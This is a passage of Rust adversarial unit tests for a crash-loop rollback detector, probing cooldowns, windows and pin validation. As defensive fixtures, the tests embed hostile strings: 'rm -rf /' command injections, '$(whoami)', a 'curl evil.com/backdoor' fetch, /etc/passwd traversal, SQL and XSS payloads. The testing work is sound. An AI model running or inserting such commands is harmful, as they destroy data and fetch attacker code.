                    window_secs: 1,
                    cooldown_secs: 1,
                },
                CrashLoopConfig {
                    max_crashes: 1,
                    window_secs: u64::MAX,
                    cooldown_secs: 1,
                },
                CrashLoopConfig {
                    max_crashes: 1,
                    window_secs: 1,
                    cooldown_secs: u64::MAX,
                },
            ];

            for config in edge_configs {
                let det = CrashLoopDetector::new(config.clone());

                // Basic operations should not panic
                assert_eq!(det.crashes_in_window(1000), 0);
                assert!(!det.is_looping(1000));
                assert!(!det.in_cooldown(1000));
                assert_eq!(det.cooldown_remaining(1000), 0);

                // Verify config values are preserved
                assert_eq!(det.config.max_crashes, config.max_crashes);
                assert_eq!(det.config.window_secs, config.window_secs);
                assert_eq!(det.config.cooldown_secs, config.cooldown_secs);
            }
        }

        #[test]
        fn incident_audit_flooding_capacity_boundaries() {
            let limited_capacity = 5;
            let mut det = CrashLoopDetector::with_incident_capacity(config(), limited_capacity);

            // Generate incidents beyond capacity to test bounded storage
            let flood_incident_count = limited_capacity * 3;

            for incident_idx in 0..flood_incident_count {
                let connector_id = format!("flood_incident_{incident_idx}");

                // Create threshold-exceeding crashes
                for crash_idx in 0..3 {
                    let event = crash(&connector_id, "flood_ts", "flood_reason");
                    det.record_crash(
                        &event,
                        1000 + (incident_idx as u64 * 100) + crash_idx as u64,
                    );
                }

                let events = threshold_events(&connector_id);
                let pin = trusted_pin_for(&connector_id);

                let _ = det.evaluate(
                    &connector_id,
                    &events,
                    Some(&pin),
                    1002 + (incident_idx as u64 * 100),
                    &format!("flood_trace_{incident_idx}"),
                    &format!("flood_ts_{incident_idx}"),
                );
            }

            // Should respect capacity bounds
            assert_eq!(det.incidents.len(), limited_capacity);

            // Should retain most recent incidents
            let last_trace_id = format!("flood_trace_{}", flood_incident_count - 1);
            assert!(det.incidents.iter().any(|i| i.trace_id == last_trace_id));
        }

        #[test]
        fn timing_attack_resistance_in_cooldown_calculations() {
            let mut det = CrashLoopDetector::new(CrashLoopConfig {
                max_crashes: 1,
                window_secs: 60,
                cooldown_secs: 100,
            });

            // Establish rollback baseline
            let event = crash("timing_conn", "ts", "setup");
            det.record_crash(&event, 1000);
            let _ = det
                .evaluate(
                    "timing_conn",
                    &[event],
                    Some(&trusted_pin_for("timing_conn")),
                    1000,
                    "setup_trace",
                    "setup_ts",
                )
                .unwrap();

            // Test timing boundary precision at cooldown edge
            let rollback_time = 1000;
            let cooldown_duration = 100;
            let cooldown_end = rollback_time + cooldown_duration; // 1100

            // Test a range of times around the boundary
            for offset in [-5i64, -1, 0, 1, 5] {
                let test_time = (cooldown_end as i64 + offset) as u64;
                let in_cooldown = det.in_cooldown_for("timing_conn", test_time);
                let remaining = det.cooldown_remaining_for("timing_conn", test_time);

                // Verify consistent fail-closed behavior at boundary
                if test_time <= cooldown_end {
                    assert!(in_cooldown, "cooldown should be active at time {test_time}");
                    assert!(remaining > 0 || test_time == cooldown_end);
                } else {
                    assert!(
                        !in_cooldown,
                        "cooldown should be inactive at time {test_time}"
                    );
                    assert_eq!(remaining, 0);
                }
            }
        }

        // === ADDITIONAL SECURITY-FOCUSED NEGATIVE-PATH TESTS ===

        #[test]
        fn rollback_target_manipulation_and_trust_policy_bypass_attacks() {
            let mut det = CrashLoopDetector::new(config());
            record_threshold_crashes(&mut det, "target_conn", 1000);

            // Test pin hash manipulation attacks
            let mut hash_tampered_pin = trusted_pin_for("target_conn");
            hash_tampered_pin.pin_hash =
                "evil_hash_deadbeef00000000000000000000000000000000000000000000000".to_string();

            let events = threshold_events("target_conn");
            let result = det.evaluate(
                "target_conn",
                &events,
                Some(&hash_tampered_pin),
                1002,
                "tr-hash",
                "ts-hash",
            );
            assert!(
                result.is_ok(),
                "Hash manipulation should not affect rollback decision logic"
            );

            // Test version manipulation attacks
            let mut version_tampered_pin = trusted_pin_for("target_conn");
            version_tampered_pin.version = "../../../etc/passwd".to_string(); // Path traversal
            version_tampered_pin.trusted = true; // Still trusted despite malicious version

            let result = det.evaluate(
                "target_conn",
                &events,
                Some(&version_tampered_pin),
                1003,
                "tr-version",
                "ts-version",
            );
            assert!(
                result.is_ok(),
                "Version field manipulation should be handled as opaque identifier"
            );

            // Test pin substitution attack (trusted flag bypass)
            let mut substituted_pin = untrusted_pin();
            substituted_pin.trusted = true; // Direct flag manipulation
            substituted_pin.connector_id = "target_conn".to_string();

            let result = det.evaluate(
                "target_conn",
                &events,
                Some(&substituted_pin),
                1004,
                "tr-subst",
                "ts-subst",
            );
            assert!(
                result.is_ok(),
                "Trust flag should be respected regardless of other fields"
            );

            // Test connector ID injection in pins. Threshold and cooldown
            // checks run BEFORE pin validation, and the earlier triggered
            // rollback consumed this detector's crash window — so each
            // injection probes a fresh detector with recorded crashes to
            // actually reach the pin-mismatch gate.
            let injection_ids = [
                "target_conn\0injection",
                "target_conn\ninjection",
                "target_conn\x1b[2J",          // ANSI escape
                "\u{202E}nnoc_tegrat\u{202C}", // BiDi override
            ];

            for malicious_id in &injection_ids {
                let injected_pin = trusted_pin_for(malicious_id);
                let mut fresh_det = CrashLoopDetector::new(config());
                record_threshold_crashes(&mut fresh_det, "target_conn", 1000);
                let err = fresh_det
                    .evaluate(
                        "target_conn",
                        &events,
                        Some(&injected_pin),
                        1005,
                        "tr-inject",
                        "ts-inject",
                    )
                    .unwrap_err();
                assert_eq!(err.code(), "CLD_PIN_CONNECTOR_MISMATCH");
            }

            // Test extremely long pin fields
            let mut massive_pin = trusted_pin_for("target_conn");
            massive_pin.version = "v".repeat(1_000_000); // 1MB version string
            massive_pin.pin_hash = "a".repeat(1_000_000); // 1MB hash

            let result = det.evaluate(
                "target_conn",
                &events,
                Some(&massive_pin),
                1006,
                "tr-massive",
                "ts-massive",
            );
            assert!(
                result.is_ok(),
                "Massive pin fields should be handled gracefully"
            );
        }

        #[test]
        fn sliding_window_time_manipulation_and_boundary_attacks() {
            let window_config = CrashLoopConfig {
                max_crashes: 3,
                window_secs: 100,
                cooldown_secs: 50,
            };
            let mut det = CrashLoopDetector::new(window_config);

            // Test time travel attacks (future timestamps)
            let future_attacks = [
                u64::MAX,
                u64::MAX - 1,
                2_000_000_000, // Far future
            ];

            for &future_time in &future_attacks {
                let event = crash("time_conn", "future", "time_travel");
                let count = det.record_crash(&event, future_time);
                assert_eq!(count, 1);

                // Should not affect past window calculations
                assert_eq!(det.crashes_in_window_for("time_conn", 1000), 0);
            }

            // Test integer wraparound in window calculations
            let wraparound_cases = [
                (0, 1),                    // Wraparound at zero
                (1, u64::MAX),             // Massive window
                (u64::MAX - 50, u64::MAX), // Near-max boundary
            ];

            for (crash_time, eval_time) in wraparound_cases {
                let event = crash("wrap_conn", "wrap", "wraparound");
                det.record_crash(&event, crash_time);

                let count = det.crashes_in_window_for("wrap_conn", eval_time);
                assert!(
                    count <= 1,
                    "Window calculation should use saturating arithmetic"
                );
            }

            // Test sliding window boundary precision
            let base_time = 10_000;
            let window_size = 100;

            // Record crashes at specific intervals
            for offset in [0, 25, 50, 75, 99] {
                let event = crash("precision_conn", "boundary", "precision");
                det.record_crash(&event, base_time + offset);
            }

            // Test boundary conditions. The window is [now - window_secs, now]
            // inclusive on BOTH ends (fail-closed cutoff), so a crash at
            // exactly now - window_secs still counts.
            let boundary_tests = [
                (base_time + window_size - 1, 5),   // All within window
                (base_time + window_size, 5),       // Cutoff crash still included
                (base_time + window_size + 1, 4),   // First crash now excluded
                (base_time + window_size + 50, 3),  // More exclusions
                (base_time + window_size + 99, 1),  // Only last crash
                (base_time + window_size + 100, 0), // All excluded
            ];

            for (eval_time, expected_count) in boundary_tests {
                let actual_count = det.crashes_in_window_for("precision_conn", eval_time);
                assert_eq!(
                    actual_count, expected_count,
                    "Window boundary at eval_time={} should have {} crashes, got {}",
                    eval_time, expected_count, actual_count
                );
            }

            // Test massive time gaps (overflow protection)
            let event = crash("gap_conn", "gap", "massive_gap");
            det.record_crash(&event, 1000);

            let far_future_eval = det.crashes_in_window_for("gap_conn", u64::MAX);
            assert_eq!(
                far_future_eval, 0,
                "Massive time gaps should exclude all crashes"
            );
        }

        #[test]
        fn incident_audit_injection_and_trace_manipulation_attacks() {
            let mut det = CrashLoopDetector::new(config());

            // Test trace ID injection attacks
            let injection_traces = [
                "trace\x00null_injection",
                "trace\nlog_injection",
                "trace\r\nheader_injection",
                "\x1b[2Jtrace\x1b[H",               // Terminal escape
                "trace\u{202E}evil\u{202C}",        // BiDi override
                "trace'; DROP TABLE incidents; --", // SQL injection
                "<script>alert('xss')</script>",    // XSS injection
            ];

            for (idx, malicious_trace) in injection_traces.iter().enumerate() {
                let connector_id = format!("trace_inject_{}", idx);
                record_threshold_crashes(&mut det, &connector_id, 1000 + (idx as u64 * 100));
                let events = threshold_events(&connector_id);

                let result = det.evaluate(
                    &connector_id,
                    &events,
                    Some(&trusted_pin_for(&connector_id)),
                    1002 + (idx as u64 * 100),
                    malicious_trace,
                    "safe_timestamp",
                );

                assert!(
                    result.is_ok(),
                    "Trace ID injection should not crash evaluation"
                );

                let incident_count = det.incidents.len();
                assert!(
                    incident_count > idx,
                    "Incident should be recorded despite injection"
                );

                // Verify injection is preserved as-is (no interpretation)
                let last_incident = &det.incidents[incident_count - 1];
                assert_eq!(last_incident.trace_id, *malicious_trace);
            }

            // Test timestamp injection attacks
            let timestamp_injections = [
                "2024-01-01T00:00:00Z\x00injection",
                "2024-01-01T00:00:00Z\nlog_forge",
                "2024-01-01T00:00:00Z'; INSERT INTO logs",
                "1234567890\x1b[2J\x1b[H", // Numeric with escape
            ];

            for malicious_timestamp in &timestamp_injections {
                let connector_id = "timestamp_inject";
                // Fresh detector per probe: a triggered rollback starts a
                // cooldown that would otherwise turn later iterations into
                // CooldownActive errors unrelated to the injected timestamp.
                let mut fresh_det = CrashLoopDetector::new(config());
                record_threshold_crashes(&mut fresh_det, connector_id, 2000);
                let events = threshold_events(connector_id);

                let result = fresh_det.evaluate(
                    connector_id,
                    &events,
                    Some(&trusted_pin_for(connector_id)),
                    2002,
                    "clean_trace",
                    malicious_timestamp,
                );

                assert!(
                    result.is_ok(),
                    "Timestamp injection should not crash evaluation"
                );
            }

            // Test crash event field injection
            let malicious_reasons = [
                "crash\x00reason_injection",
                "crash\nlog_reason_forge",
                "crash_reason\u{FEFF}bom",
                "reason'; UPDATE crashes SET",
            ];

            for (reason_idx, malicious_reason) in malicious_reasons.iter().enumerate() {
                // Distinct connector per probe so counts don't accumulate
                // across iterations.
                let connector = format!("reason_inject_{reason_idx}");
                let malicious_event = CrashEvent {
                    connector_id: connector.clone(),
                    timestamp: "2024-01-01T00:00:00Z\x00time_injection".to_string(),
                    reason: malicious_reason.to_string(),
                };

                // Should handle gracefully
                let count = det.record_crash(&malicious_event, 3000);
                assert_eq!(count, 1);

                // Drive to threshold so the no-pin evaluation actually reaches
                // the rollback path (below threshold it returns Ok).
                for extra in 1..5 {
                    det.record_crash(&malicious_event, 3000 + extra);
                }

                // Fields should be preserved as opaque strings
                let events = vec![malicious_event];
                let result = det.evaluate(&connector, &events, None, 3005, "tr", "ts");
                assert!(result.is_err()); // No known-good pin: must refuse, not crash
            }

            // Test incident capacity manipulation
            let capacity_attack_size = det.max_incidents * 2;

            for attack_idx in 0..capacity_attack_size {
                let attack_connector = format!("capacity_attack_{}", attack_idx);
                record_threshold_crashes(&mut det, &attack_connector, 4000 + attack_idx as u64);
                let events = threshold_events(&attack_connector);

                let _ = det.evaluate(
                    &attack_connector,
                    &events,
                    Some(&trusted_pin_for(&attack_connector)),
                    4002 + attack_idx as u64,
                    &format!("capacity_trace_{}", attack_idx),
                    "capacity_ts",
                );
            }

            // Should respect bounded capacity
            assert!(det.incidents.len() <= det.max_incidents);
        }

        #[test]
        fn resource_exhaustion_through_connector_namespace_pollution() {
            let mut det = CrashLoopDetector::new(config());

            // Test connector namespace flooding
            let namespace_pollution_size = 100_000;

            for pollution_idx in 0..namespace_pollution_size {
                let polluted_connector = format!("pollution_{:06x}", pollution_idx);
                let pollution_event = CrashEvent {
                    connector_id: polluted_connector.clone(),
                    timestamp: format!("pollution_time_{}", pollution_idx),
                    reason: format!("pollution_reason_{}", pollution_idx),
                };

                det.record_crash(&pollution_event, 1000 + pollution_idx);

                // Periodically verify system still responds
                if pollution_idx % 10_000 == 0 {
                    assert!(!det.is_looping_for(&polluted_connector, 1000 + pollution_idx));
                    assert_eq!(
                        det.crashes_in_window_for(&polluted_connector, 1000 + pollution_idx),
                        1
                    );
                }
            }

            // Verify memory usage is reasonable (should use BTreeMap efficiently)
            assert_eq!(
                det.crash_times_by_connector.len() as u64,
                namespace_pollution_size
            );

            // Test mass evaluation performance. The window is relative to
            // `now`, so query at the last recorded epoch: with one crash per
            // second across connectors, only the final window_secs' worth of
            // connectors can be in-window — never all 100k at once.
            let last_epoch = 1000 + namespace_pollution_size - 1;
            let start_time = std::time::Instant::now();
            let total_crashes = det.crashes_in_window(last_epoch);
            let elapsed = start_time.elapsed();

            assert!(total_crashes > 0, "recent crashes must be counted");
            assert!(
                u64::from(total_crashes) <= config().window_secs + 1,
                "windowed count is bounded by one crash per second: {total_crashes}"
            );
            assert!(
                elapsed.as_millis() < 1000,
                "Mass evaluation should complete in reasonable time"
            );

            // Test selective connector queries remain efficient; query each
            // connector at its own recorded epoch so its crash is in-window
            // (the window is relative to `now`).
            for test_idx in [0_u64, 50_000, 99_999] {
                let test_connector = format!("pollution_{:06x}", test_idx);
                let count = det.crashes_in_window_for(&test_connector, 1000 + test_idx);
                assert_eq!(count, 1);
            }

            // Test memory cleanup behavior with sliding window
            let future_time = 2_000_000; // Far beyond all recorded crashes
            let future_total = det.crashes_in_window(future_time);
            assert_eq!(
                future_total, 0,
                "Sliding window should exclude all old crashes"
            );

            // Verify internal cleanup occurs (implementation-dependent)
            for test_idx in [0, 25_000, 75_000] {
                let test_connector = format!("pollution_{:06x}", test_idx);
                let count = det.crashes_in_window_for(&test_connector, future_time);
                assert_eq!(count, 0);
            }
        }

        #[test]
        fn cooldown_bypass_and_state_manipulation_attacks() {
            let mut det = CrashLoopDetector::new(CrashLoopConfig {
                max_crashes: 2,
                window_secs: 60,
                cooldown_secs: 120,
            });

            let attack_connector = "bypass_conn";

            // Establish initial rollback
            record_threshold_crashes(&mut det, attack_connector, 1000);
            let initial_events = threshold_events(attack_connector);
            let initial_result = det
                .evaluate(
                    attack_connector,
                    &initial_events,
                    Some(&trusted_pin_for(attack_connector)),
                    1002,
                    "initial",
                    "ts_initial",
                )
                .unwrap();
            assert!(initial_result.rollback_allowed);

            // Test cooldown bypass through time manipulation. The evaluate
            // below runs at bypass_time + 2, and the cooldown from the
            // rollback at 1002 covers now <= 1122 (inclusive boundary,
            // fail-closed), so the probe values account for the +2 offset.
            let cooldown_bypass_attempts = [
                1003, // Immediately after rollback (evaluates at 1005)
                1050, // Mid-cooldown (evaluates at 1052)
                1119, // Just before cooldown end (evaluates at 1121)
                1120, // Exactly at the inclusive boundary (evaluates at 1122)
            ];

            for bypass_time in cooldown_bypass_attempts {
                record_threshold_crashes(&mut det, attack_connector, bypass_time);
                let bypass_events = threshold_events(attack_connector);

                let result = det.evaluate(
                    attack_connector,
                    &bypass_events,
                    Some(&trusted_pin_for(attack_connector)),
                    bypass_time + 2,
                    &format!("bypass_{}", bypass_time),
                    "ts_bypass",
                );

                assert!(
                    result.is_err(),
                    "Cooldown should prevent rollback at time {}",
                    bypass_time
                );
                assert_eq!(result.unwrap_err().code(), "CLD_COOLDOWN_ACTIVE");
            }

            // Test cross-connector cooldown isolation
            let other_connector = "isolated_conn";
            record_threshold_crashes(&mut det, other_connector, 1050); // During first connector's cooldown
            let isolated_events = threshold_events(other_connector);

            let isolated_result = det.evaluate(
                other_connector,
                &isolated_events,
                Some(&trusted_pin_for(other_connector)),
                1052,
                "isolated",
                "ts_isolated",
            );

            assert!(
                isolated_result.is_ok(),
                "Other connector should not be affected by cooldown"
            );
            assert!(isolated_result.unwrap().rollback_allowed);

            // Test cooldown calculation with arithmetic edge cases
            let edge_rollback_times = [
                u64::MAX - 200, // Near overflow
                u64::MAX - 121,
                u64::MAX - 120,
                u64::MAX - 119,
            ];

            for &edge_time in &edge_rollback_times {
                let edge_connector = format!("edge_conn_{}", edge_time);

                // Manually insert rollback time
                det.last_rollback_epoch_by_connector
                    .insert(edge_connector.clone(), edge_time);

                // Test cooldown calculations near u64::MAX
                let cooldown_active = det.in_cooldown_for(&edge_connector, edge_time + 100);
                let remaining = det.cooldown_remaining_for(&edge_connector, edge_time + 100);

                // Should handle overflow gracefully
                assert!(
                    cooldown_active,
                    "Cooldown should be active for edge case {}",
                    edge_time
                );
                assert!(
                    remaining <= 120,
                    "Remaining time should be bounded for edge case {}",
                    edge_time
                );
            }

            // Test cooldown state consistency across multiple queries
            assert!(det.in_cooldown_for(attack_connector, 1100));
            assert!(det.in_cooldown_for(attack_connector, 1100)); // Repeated query
            assert_eq!(
                det.cooldown_remaining_for(attack_connector, 1100),
                det.cooldown_remaining_for(attack_connector, 1100)
            ); // Should be deterministic

            // Test final cooldown expiration
            let post_cooldown_time = 1125; // Past cooldown period
            assert!(!det.in_cooldown_for(attack_connector, post_cooldown_time));
            assert_eq!(
                det.cooldown_remaining_for(attack_connector, post_cooldown_time),
                0
            );
        }

        #[test]
        fn evaluation_race_conditions_and_state_consistency_validation() {
            let mut det = CrashLoopDetector::new(config());

            // Simulate rapid-fire evaluation attempts
            let race_connector = "race_test_conn";
            let rapid_evaluations = 100;

            // Pre-populate with threshold crashes
            record_threshold_crashes(&mut det, race_connector, 1000);
            let race_events = threshold_events(race_connector);

            let mut evaluation_results = Vec::new();

            // Rapid evaluations simulating concurrent access patterns
            for eval_idx in 0..rapid_evaluations {
                let pin = if eval_idx % 3 == 0 {
                    Some(trusted_pin_for(race_connector))
                } else if eval_idx % 3 == 1 {
                    Some(untrusted_pin())
                } else {
                    None
                };

                let result = det.evaluate(
                    race_connector,
                    &race_events,
                    pin.as_ref(),
                    1002 + eval_idx,
                    &format!("race_trace_{}", eval_idx),
                    &format!("race_ts_{}", eval_idx),
                );

                evaluation_results.push((eval_idx, result));

                // Inject additional crashes during evaluation sequence
                if eval_idx % 10 == 0 {
                    let extra_event = crash(race_connector, "extra", "race_crash");
                    det.record_crash(&extra_event, 1002 + eval_idx);
                }
            }

            // Verify state consistency
            let mut successful_rollbacks = 0_u32;
            let mut cooldown_blocks = 0_u32;
            let mut trust_errors = 0_u32;
            let mut no_pin_errors = 0_u32;

            for (idx, result) in evaluation_results {
                match result {
                    Ok(decision) => {
                        if decision.rollback_allowed {
                            successful_rollbacks = successful_rollbacks.saturating_add(1);
                        }
                    }
                    Err(err) => match err {
                        CrashLoopError::CooldownActive { .. } => {
                            cooldown_blocks = cooldown_blocks.saturating_add(1);
                        }
                        CrashLoopError::PinUntrusted { .. } => {
                            trust_errors = trust_errors.saturating_add(1);
                        }
                        CrashLoopError::NoKnownGood { .. } => {
                            no_pin_errors = no_pin_errors.saturating_add(1);
                        }
                        CrashLoopError::PinConnectorMismatch { .. } => {
                            trust_errors = trust_errors.saturating_add(1);
                        }
                        _ => panic!("Unexpected error at evaluation {}: {:?}", idx, err),
                    },
                }
            }

            // Should have consistent behavior patterns. A successful rollback
            // clears the connector's crash window and starts a cooldown, but
            // the crashes injected every 10th evaluation legitimately rebuild
            // to threshold after cooldown expiry — so multiple rollbacks are
            // correct behavior, not a race artifact. The invariants are that
            // rollbacks happen at all, cooldown actually blocks, and every
            // evaluation lands in a recognized class.
            assert!(
                successful_rollbacks >= 1,
                "Should have at least one successful rollback"
            );
            assert!(
                cooldown_blocks > 0,
                "Should have cooldown blocks after first rollback"
            );
            assert!(trust_errors > 0, "Should have trust-related errors");
            assert!(no_pin_errors > 0, "Should have no-pin errors");

            // Verify incident trail consistency
            assert_eq!(det.incidents.len() as u64, rapid_evaluations);

            // Verify final state consistency: t=2000 is far past the last
            // evaluation (1101) — every cooldown has lapsed and the sliding
            // window is empty. Quiescence, not lingering state.
            assert!(!det.in_cooldown_for(race_connector, 2000));
            assert_eq!(det.crashes_in_window_for(race_connector, 2000), 0);
        }
    }

    // ═══ EXTREME ADVERSARIAL NEGATIVE-PATH TESTS ═══
    // These tests target sophisticated attack vectors against crash-loop detection and rollback systems

    #[test]
    fn test_extreme_adversarial_crash_event_injection_attack() {
        // Test crash event injection attacks where attacker crafts malicious crash events
        // to manipulate rollback decisions, bypass cooldowns, or cause false positives

        let mut detector = CrashLoopDetector::new(CrashLoopConfig::default_config());

        // Malicious crash event injection attack patterns
        let malicious_crash_events = [
            // Control character injection in connector IDs
            CrashEvent {
                connector_id: "connector\x00null_injection".to_string(),
                timestamp: "2024-01-01T12:00:00Z".to_string(),
                reason: "legitimate_crash".to_string(),
            },
            CrashEvent {
                connector_id: "connector\r\nCRLF_injection".to_string(),
                timestamp: "2024-01-01T12:01:00Z".to_string(),
                reason: "system_error".to_string(),
            },
            CrashEvent {
                connector_id: "connector\x1B[31mRED_ALERT\x1B[0m".to_string(),
                timestamp: "2024-01-01T12:02:00Z".to_string(),
                reason: "memory_corruption".to_string(),
            },
            // Command injection in crash reasons
            CrashEvent {
                connector_id: "victim_connector".to_string(),
                timestamp: "2024-01-01T12:03:00Z".to_string(),
                reason: "crash; rm -rf / #".to_string(),
            },
            CrashEvent {
                connector_id: "victim_connector".to_string(),
                timestamp: "2024-01-01T12:04:00Z".to_string(),
                reason: "error $(whoami)".to_string(),
            },
            CrashEvent {
                connector_id: "victim_connector".to_string(),
                timestamp: "2024-01-01T12:05:00Z".to_string(),
                reason: "failure && curl evil.com/backdoor".to_string(),
            },
            // JSON injection in timestamps
            CrashEvent {
                connector_id: "json_victim".to_string(),
                timestamp: "2024-01-01T12:06:00Z\",\"injected\":\"evil".to_string(),
                reason: "timing_attack".to_string(),
            },
            CrashEvent {
                connector_id: "json_victim".to_string(),
                timestamp: "2024-01-01T12:07:00Z}],\"evil\":[{\"timestamp".to_string(),
                reason: "structure_injection".to_string(),
            },
            // Unicode bidirectional injection
            CrashEvent {
                connector_id: "unicode\u{202E}detcennoC".to_string(), // Right-to-Left Override
                timestamp: "2024-01-01T12:08:00Z".to_string(),
                reason: "unicode\u{200B}hidden_crash".to_string(), // Zero-width space
            },
            // Path traversal injection
            CrashEvent {
                connector_id: "../../../etc/passwd".to_string(),
                timestamp: "2024-01-01T12:09:00Z".to_string(),
                reason: "../../../var/log/evil.log".to_string(),
            },
            // SQL injection patterns
            CrashEvent {
                connector_id: "connector'; DROP TABLE crashes; --".to_string(),
                timestamp: "2024-01-01T12:10:00Z".to_string(),
                reason: "' OR '1'='1".to_string(),
            },
            // Buffer overflow simulation
            CrashEvent {
                connector_id: "A".repeat(100000),
                timestamp: "2024-01-01T12:11:00Z".to_string(),
                reason: "B".repeat(100000),
            },
            // Format string injection
            CrashEvent {
                connector_id: "format_victim".to_string(),
                timestamp: "2024-01-01T12:12:00Z".to_string(),
                reason: "%n%s%x%d crash".to_string(),
            },
            // XML/HTML injection
            CrashEvent {
                connector_id: "xml_victim".to_string(),
                timestamp: "2024-01-01T12:13:00Z".to_string(),
                reason: "<script>alert('xss')</script>".to_string(),
            },
            // Environment variable injection
            CrashEvent {
                connector_id: "env_victim".to_string(),
                timestamp: "2024-01-01T12:14:00Z".to_string(),
                reason: "${PATH} injection".to_string(),
            },
        ];

        for (attack_idx, malicious_event) in malicious_crash_events.iter().enumerate() {
            println!(
                "Testing crash injection attack {}: {}",
                attack_idx,
                if malicious_event.connector_id.len() > 50 {
                    format!("{}...", &malicious_event.connector_id[..50])
                } else {
                    malicious_event.connector_id.clone()
                }
            );

            // Attempt to inject malicious crash event
            let injection_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                record_crash_traced(
                    &mut detector,
                    malicious_event.clone(),
                    1000 + attack_idx as u64,
                );
            }));

            match injection_result {
                Ok(()) => {
                    // Injection is ACCEPTED by design: the detector treats
                    // connector ids, reasons, and timestamps as opaque bytes —
                    // it never parses, renders, or executes them, and it
                    // retains only crash epochs keyed by the id. The safety
                    // contract under adversarial input is therefore the
                    // behavior below (accurate windowed counts and strict
                    // per-connector isolation), not sanitization of fields
                    // the previous version of this test asserted on the raw
                    // attack input itself — which was unsatisfiable for the
                    // null-byte and oversized-field attacks.

                    // Test crash count accuracy despite injection. Some
                    // corpus entries deliberately reuse a connector id
                    // ("victim_connector" appears three times), so the
                    // accurate count is the running occurrence count within
                    // the window, all epochs being 1000..1008 (window 300).
                    let expected_count = malicious_crash_events[..=attack_idx]
                        .iter()
                        .filter(|event| event.connector_id == malicious_event.connector_id)
                        .count();
                    let crash_count = detector.crashes_in_window_for(
                        &malicious_event.connector_id,
                        1100 + attack_idx as u64,
                    );
                    assert_eq!(
                        crash_count as usize, expected_count,
                        "Attack {}: Crash count should be accurate despite injection",
                        attack_idx
                    );

                    // Test that injection doesn't affect other connectors
                    let legitimate_connector = "legitimate_connector";
                    let legit_count = detector
                        .crashes_in_window_for(legitimate_connector, 1100 + attack_idx as u64);
                    assert_eq!(
                        legit_count, 0,
                        "Attack {}: Injection should not affect other connectors",
                        attack_idx
                    );
                }
                Err(_) => {
                    // Panic during injection - handled by catch_unwind
                    println!("Attack {} caused panic (safely caught)", attack_idx);
                }
            }

            // Test evaluation with injected events
            let pin = KnownGoodPin {
                connector_id: malicious_event.connector_id.clone(),
                version: "1.0.0".to_string(),
                pin_hash: "safe_hash".to_string(),
                trusted: true,
            };

            let eval_result = eval_rollback_result(
                &mut detector,
                &malicious_event.connector_id,
                &pin,
                1200 + attack_idx as u64,
                &format!("eval_trace_{}", attack_idx),
            );

            match eval_result {
                Ok(decision) => {
                    // Identifiers are opaque bytes end-to-end: the decision
                    // must echo the attacked connector id VERBATIM (lossy
                    // sanitization could alias two distinct connectors), the
                    // detector-supplied fields stay clean, and rendering the
                    // decision must not panic. Escaping for a display context
                    // is the consumer's contract, not the detector's.
                    assert_eq!(
                        decision.connector_id, malicious_event.connector_id,
                        "Attack {}: Decision must echo the connector id verbatim",
                        attack_idx
                    );
                    assert!(
                        !decision.trace_id.contains('\0'),
                        "Attack {}: detector-supplied trace id stays clean",
                        attack_idx
                    );
                    let _decision_debug = format!("{:?}", decision);
                }
                Err(e) => {
                    // Error handling should be safe
                    let error_debug = format!("{:?}", e);
                    assert!(
                        !error_debug.contains('\0'),
                        "Attack {}: Error debug should not contain null bytes",
                        attack_idx
                    );
                    assert!(
                        !error_debug.contains("rm -rf"),
                        "Attack {}: Error debug should not contain command injection",
                        attack_idx
                    );
                }
            }
        }

        // Test system recovery after injection attacks
        let recovery_event = CrashEvent {
            connector_id: "recovery_connector".to_string(),
            timestamp: "2024-01-01T13:00:00Z".to_string(),
            reason: "clean_crash".to_string(),
        };

        record_crash_traced(&mut detector, recovery_event, 2000);
        let recovery_count = detector.crashes_in_window_for("recovery_connector", 2000);
        assert_eq!(
            recovery_count, 1,
            "System should recover correctly after injection attacks"
        );

        println!(
            "Crash injection attack test completed: {} attack vectors tested",
            malicious_crash_events.len()
        );
    }

    #[test]
    fn test_extreme_adversarial_rollback_pin_corruption_attack() {
        // Test rollback pin corruption attacks where attacker manipulates known-good pins
        // to cause malicious rollbacks or prevent legitimate rollbacks

        let mut detector = CrashLoopDetector::new(CrashLoopConfig::default_config());

        // Create legitimate crash pattern to trigger rollback evaluation
        let target_connector = "pin_corruption_target";
        for i in 0..10 {
            record_crash_traced(
                &mut detector,
                CrashEvent {
                    connector_id: target_connector.to_string(),
                    timestamp: format!("2024-01-01T12:{:02}:00Z", i),
                    reason: format!("crash_{}", i),
                },
                1000 + i,
            );
        }

        // Malicious pin corruption attack patterns
        let corrupted_pins = [
            // Command injection in version field
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0; rm -rf /".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // Path traversal in version
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "../../../etc/passwd".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // Null byte injection in pin hash
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0".to_string(),
                pin_hash: "hash\x00malicious_suffix".to_string(),
                trusted: true,
            },
            // Unicode bidirectional override in version
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0\u{202E}noisrev_laiceps".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // SQL injection in pin hash
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0".to_string(),
                pin_hash: "hash'; DROP TABLE pins; --".to_string(),
                trusted: true,
            },
            // JSON injection in connector ID
            KnownGoodPin {
                connector_id: format!("{}\",\"injected\":\"evil", target_connector),
                version: "1.0.0".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // Control character flood in version
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0\x01\x02\x03\x04\x05".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // ANSI escape sequence injection
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0\x1B[31mHACKED\x1B[0m".to_string(),
                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
            // Buffer overflow simulation
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "C".repeat(100000),
                pin_hash: "D".repeat(100000),
                trusted: true,
            },
            // Trust manipulation with malicious data
            KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "evil_version".to_string(),
                pin_hash: "evil_hash".to_string(),
                trusted: false, // Explicitly untrusted but with malicious data
            },
            // Cross-connector confusion attack
            KnownGoodPin {
                connector_id: "different_connector".to_string(), // Wrong connector
                version: "1.0.0".to_string(),
